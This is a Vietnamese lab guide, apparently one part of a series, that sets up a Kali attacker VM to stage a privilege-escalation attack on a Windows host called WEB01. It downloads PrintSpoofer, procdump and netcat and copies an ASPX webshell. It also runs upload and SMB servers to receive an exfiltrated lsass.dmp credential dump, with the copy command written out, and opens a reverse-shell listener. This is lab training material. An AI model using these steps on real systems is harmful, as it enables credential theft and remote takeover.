# 05 — Setup Kali (attacker)

Mục tiêu: dựng VM Kali ở `10.10.10.50`, cài các tool và malware để serve cho WEB01 download.

## 1. Tạo VM Kali trong VirtualBox

- Tải Kali OVA → File → Import Appliance → chọn OVA.
- RAM 4 GB, 2 vCPU, 30 GB ổ.
- **Settings → Network**:
  - Adapter 1: **Host-Only** (lab) — `vboxnet0`.
  - Adapter 2: **NAT** (giữ luôn để cập nhật apt/git).

## 2. Đăng nhập và set IP tĩnh

User mặc định `kali` / `kali`.

```bash
sudo nano /etc/network/interfaces
```

```text
auto eth0
iface eth0 inet static
    address 10.10.10.50
    netmask 255.255.255.0
```

> Nếu Kali có 2 NIC, `eth0` là Host-Only và `eth1` là NAT (hoặc ngược lại — kiểm tra `ip route` và `ip a`).

## 3. Cài tool tấn công cơ bản

```bash
sudo apt update
sudo apt install -y \
  nmap \
  curl wget \
  impacket-scripts \
  evil-winrm \
  netcat-traditional \
  python3-pip \
  smbclient
```

Test:

## 4. Tải binary Windows về `~/lab/`

```bash
mkdir -p ~/lab && cd ~/lab
```

| File | Lệnh tham khảo |
|---|---|
| `PrintSpoofer64.exe` | `wget https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe` |
| `procdump64.exe` | `wget https://download.sysinternals.com/files/Procdump.zip && unzip Procdump.zip procdump64.exe` |
| `nc64.exe` | `wget https://github.com/int0x33/nc.exe/raw/master/nc64.exe` |


> **Verify SHA256** sau khi tải, tiến hành kiểm tra kỹ chữ ký số và hash. Nếu không đúng → **xoá file**, tải lại từ chính chủ; tuyệt đối không chạy binary lạ trong lab.

## 5. Sao chép `cmdasp.aspx` từ kali

```bash
cp /usr/share/webshell/aspx/cmdasp.aspx ~/lab/
```

## 6. Khởi động HTTP server để WEB01 tải tool

```bash
cd ~/lab
python3 -m http.server 8000
```


## 7. (Tuỳ chọn) Bật HTTP server có hỗ trợ PUT để nhận lsass.dmp

`python3 -m http.server` chỉ hỗ trợ GET. Để nhận file dump, có 2 lựa chọn:

### Lựa chọn A — `uploadserver`

```bash
pip install --break-system-packages uploadserver
cd ~/lab/incoming
python3 -m uploadserver 8001
# WEB01 -> POST http://10.10.10.50:8001/upload  với form field 'files'
```

### Lựa chọn B — SMB share (impacket)

```bash
sudo impacket-smbserver loot $(pwd) -smb2support
```

Trên WEB01 (SYSTEM shell):
```cmd
copy C:\Windows\Temp\lsass.dmp \\10.10.10.50\loot\lsass.dmp
```

## 8. Listener cho reverse shell

```bash
nc -lvnp 4444
```

Cứ để cửa sổ này mở; nó sẽ nhận shell SYSTEM khi PrintSpoofer kích hoạt ở phase 06.

## 9. Cấu trúc thư mục `~/lab/` cuối cùng

```
~/lab/
├── PrintSpoofer64.exe
├── procdump64.exe
├── nc64.exe
├── cmdasp.aspx
└── incoming/                
```

→ Chuyển sang [06 — Attack walkthrough](06-attack-walkthrough.md)
